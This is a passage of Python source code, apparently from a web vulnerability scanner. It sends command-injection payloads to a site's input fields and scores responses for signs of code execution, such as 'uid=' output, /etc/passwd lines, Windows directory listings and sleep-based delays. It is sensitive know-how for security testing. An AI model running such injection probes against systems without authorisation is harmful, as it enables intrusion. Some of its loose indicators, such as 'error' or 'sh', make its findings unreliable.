                "linux", "windows", "darwin",  # uname output
                "total", "directory of",  # ls/dir output
                "vulnerable"  # echo output
            ]
            if any(indicator in content_lower for indicator in command_indicators):
                return True

        # PHP code injection detection
        elif rce_type == "code_injection_php":
            php_indicators = [
                "uid=", "gid=", "<?php", "parse error", "fatal error",
                "call to undefined function", "syntax error"
            ]
            if any(indicator in content_lower for indicator in php_indicators):
                return True

        # Deserialization detection
        elif rce_type == "deserialization":
            deserial_indicators = [
                "object", "serialization", "unserialize", "readobject",
                "java.lang", "exception", "error"
            ]
            if any(indicator in content_lower for indicator in deserial_indicators):
                return True

        return False

    def _extract_rce_evidence(self, response: Dict[str, Any], rce_type: str) -> str:
        """Extract evidence of RCE from response."""
        content = response.get("content", "")

        # Extract command output patterns
        lines = content.split('\n')[:10]
        evidence_lines = [line.strip() for line in lines if line.strip()][:5]

        return '\n'.join(evidence_lines) if evidence_lines else "RCE detected"

    def _calculate_rce_confidence(self, response: Dict[str, Any], rce_type: str) -> str:
        """Calculate confidence level for RCE detection."""
        content = response.get("content", "").lower()

        # High confidence patterns
        high_confidence_patterns = {
            "command_injection_unix": ["uid=", "gid=", "groups="],
            "command_injection_windows": ["directory of", "administrator"],
            "code_injection_php": ["uid=", "gid=", "<?php"],
            "deserialization": ["java.lang", "serialization"]
        }

        patterns = high_confidence_patterns.get(rce_type, [])
        if any(pattern in content for pattern in patterns):
            return "High"

        # Medium confidence for system-like output
        system_indicators = ["root", "system", "admin", "user", "total"]
        if any(indicator in content for indicator in system_indicators):
            return "Medium"

        return "Low"

    async def _test_enhanced_command_injection(self, inputs: List[Dict[str, Any]], show_progress: bool):
        """
        Enhanced command injection testing with better detection.

        Args:
            inputs: List of input points to test
            show_progress: Whether to show progress
        """
        if not inputs:
            return

        self.logger.info(f"Testing {len(inputs)} inputs for command injection")

        if show_progress:
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                BarColumn(),
                TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
                TimeElapsedColumn(),
                refresh_per_second=4,
                transient=True
            ) as progress:
                task = progress.add_task("Testing command injection...", total=len(inputs))

                for input_data in inputs:
                    await self._test_input_enhanced_command_injection(input_data)
                    progress.update(task, advance=1)

                    if self.delay_between_tests > 0:
                        await asyncio.sleep(self.delay_between_tests)
        else:
            for input_data in inputs:
                await self._test_input_enhanced_command_injection(input_data)
                if self.delay_between_tests > 0:
                    await asyncio.sleep(self.delay_between_tests)

    async def _test_input_enhanced_command_injection(self, input_data: Dict[str, Any]):
        """
        Test a single input for enhanced command injection vulnerabilities.

        Args:
            input_data: Input data dictionary
        """
        input_name = input_data.get("name", "")
        if not input_name:
            return

        # Test Unix command injection
        for payload in self.command_injection_payloads["unix"][:self.max_payloads_per_test]:
            try:
                vulnerability = await self._test_enhanced_command_payload(input_data, payload, "unix")
                if vulnerability:
                    self.discovered_vulnerabilities.append(vulnerability)
                    self.stats["command_injection"] += 1
                    self.stats["vulnerabilities_found"] += 1

                    self.logger.debug(f"Command injection found: {vulnerability['type']} in {input_name}")
                    break

            except Exception as e:
                self.logger.debug(f"Error testing command injection payload on {input_name}: {e}")
                self.stats["test_errors"] += 1

            self.stats["total_tests"] += 1

        # Test Windows command injection
        for payload in self.command_injection_payloads["windows"][:self.max_payloads_per_test]:
            try:
                vulnerability = await self._test_enhanced_command_payload(input_data, payload, "windows")
                if vulnerability:
                    self.discovered_vulnerabilities.append(vulnerability)
                    self.stats["command_injection"] += 1
                    self.stats["vulnerabilities_found"] += 1

                    self.logger.debug(f"Command injection found: {vulnerability['type']} in {input_name}")
                    break

            except Exception as e:
                self.logger.debug(f"Error testing command injection payload on {input_name}: {e}")
                self.stats["test_errors"] += 1

            self.stats["total_tests"] += 1

    async def _test_enhanced_command_payload(self, input_data: Dict[str, Any], payload: str,
                                           platform: str) -> Optional[Dict[str, Any]]:
        """
        Test a specific enhanced command injection payload.

        Args:
            input_data: Input data dictionary
            payload: Command injection payload
            platform: Platform type (unix/windows)

        Returns:
            Vulnerability data if found, None otherwise
        """
        try:
            # Prepare the test request
            test_data = await self._prepare_test_request(input_data, payload)
            if not test_data:
                return None

            # Send the test request
            start_time = time.time()
            response = await self.http_client.request(
                method=test_data["method"],
                url=test_data["url"],
                data=test_data.get("data"),
                params=test_data.get("params"),
                timeout=self.test_timeout
            )
            response_time = time.time() - start_time

            # Analyze response for command injection indicators
            if self._analyze_enhanced_command_response(response, payload, platform, response_time):
                return {
                    "type": f"Command Injection ({platform})",
                    "severity": "Critical",
                    "input_name": input_data.get("name"),
                    "input_type": input_data.get("type"),
                    "payload": payload,
                    "url": test_data["url"],
                    "method": test_data["method"],
                    "parameter": input_data.get("name"),
                    "evidence": self._extract_enhanced_command_evidence(response, platform),
                    "response_time": response_time,
                    "status_code": response.get("status_code"),
                    "confidence": self._calculate_enhanced_command_confidence(response, platform, response_time),
                    "impact": "System command execution, potential full compromise",
                    "recommendation": "Use parameterized commands, validate input strictly"
                }

        except asyncio.TimeoutError:
            # Timeout might indicate sleep command execution
            if "sleep" in payload.lower():
                return {
                    "type": f"Command Injection (time-based, {platform})",
                    "severity": "Critical",
                    "input_name": input_data.get("name"),
                    "payload": payload,
                    "url": test_data["url"],
                    "evidence": "Request timeout indicates command execution",
                    "confidence": "Medium",
                    "impact": "Time-based command injection confirmed",
                    "recommendation": "Use parameterized commands, validate input strictly"
                }
        except Exception as e:
            self.logger.debug(f"Error in enhanced command payload test: {e}")

        return None

    def _analyze_enhanced_command_response(self, response: Dict[str, Any], payload: str,
                                         platform: str, response_time: float) -> bool:
        """
        Enhanced analysis for command injection indicators.

        Args:
            response: HTTP response data
            payload: Command injection payload used
            platform: Platform type
            response_time: Response time in seconds

        Returns:
            True if command injection detected
        """
        content = response.get("content", "")
        status_code = response.get("status_code", 0)

        if status_code != 200:
            return False

        content_lower = content.lower()

        # Time-based detection
        if "sleep" in payload.lower() and response_time > 4.0:
            return True

        # Platform-specific command output detection
        if platform == "unix":
            unix_indicators = [
                "uid=", "gid=", "groups=",  # id command
                "root:", "daemon:", "bin:",  # /etc/passwd content
                "total ", "drwx", "-rw-",  # ls -la output
                "linux", "darwin", "freebsd",  # uname output
                "/bin/", "/usr/", "/etc/",  # Unix paths
                "bash", "sh", "zsh"  # Shell indicators
            ]

            # High confidence patterns
            high_confidence = ["uid=", "gid=", "groups="]
            if any(pattern in content_lower for pattern in high_confidence):
                return True

            # Medium confidence - need multiple indicators
            medium_matches = sum(1 for pattern in unix_indicators if pattern in content_lower)
            if medium_matches >= 2:
                return True

        elif platform == "windows":
            windows_indicators = [
                "directory of", "volume in drive",  # dir command
                "administrator", "system", "users",  # whoami output
                "windows", "microsoft",  # systeminfo output
                "c:\\", "d:\\", "program files",  # Windows paths
                "cmd.exe", "powershell.exe"  # Shell indicators
            ]

            # High confidence patterns
            high_confidence = ["directory of", "volume in drive"]
            if any(pattern in content_lower for pattern in high_confidence):
                return True

            # Medium confidence - need multiple indicators
            medium_matches = sum(1 for pattern in windows_indicators if pattern in content_lower)
            if medium_matches >= 2:
                return True

        # Check for echo command output
        if "echo" in payload.lower():
            # Look for the echoed string in response
            echo_patterns = ["vulnerable", "test", "injection"]
            if any(pattern in content_lower for pattern in echo_patterns):
                return True

        return False

    def _extract_enhanced_command_evidence(self, response: Dict[str, Any], platform: str) -> str:
        """Extract enhanced evidence of command injection from response."""
        content = response.get("content", "")

        # Extract relevant command output
        lines = content.split('\n')
        evidence_lines = []

        for line in lines[:15]:  # Check first 15 lines
            line_lower = line.lower().strip()
            if not line_lower:
                continue

            # Unix command output patterns
            if platform == "unix":
                if any(pattern in line_lower for pattern in ["uid=", "gid=", "total ", "drwx", "linux"]):
                    evidence_lines.append(line.strip())

            # Windows command output patterns
            elif platform == "windows":
                if any(pattern in line_lower for pattern in ["directory of", "administrator", "windows"]):
                    evidence_lines.append(line.strip())

            if len(evidence_lines) >= 5:
                break

        return '\n'.join(evidence_lines) if evidence_lines else "Command injection detected"

    def _calculate_enhanced_command_confidence(self, response: Dict[str, Any], platform: str,
                                             response_time: float) -> str:
        """Calculate enhanced confidence level for command injection detection."""
        content = response.get("content", "").lower()

        confidence_score = 0

        # Time-based confidence
        if response_time > 5.0:
            confidence_score += 80
        elif response_time > 3.0:
            confidence_score += 50

        # Platform-specific high confidence patterns
        if platform == "unix":
            high_patterns = ["uid=", "gid=", "groups="]
            medium_patterns = ["root:", "total ", "drwx", "linux"]
        else:  # windows
            high_patterns = ["directory of", "volume in drive"]
            medium_patterns = ["administrator", "windows", "c:\\"]

        # High confidence indicators
        high_matches = sum(1 for pattern in high_patterns if pattern in content)
        confidence_score += high_matches * 40

        # Medium confidence indicators
        medium_matches = sum(1 for pattern in medium_patterns if pattern in content)
        confidence_score += medium_matches * 20

        # Convert to confidence level
        if confidence_score >= 80:
            return "Very High"
        elif confidence_score >= 60:
            return "High"
        elif confidence_score >= 40:
            return "Medium"
        elif confidence_score >= 20:
            return "Low"
        else:
            return "Very Low"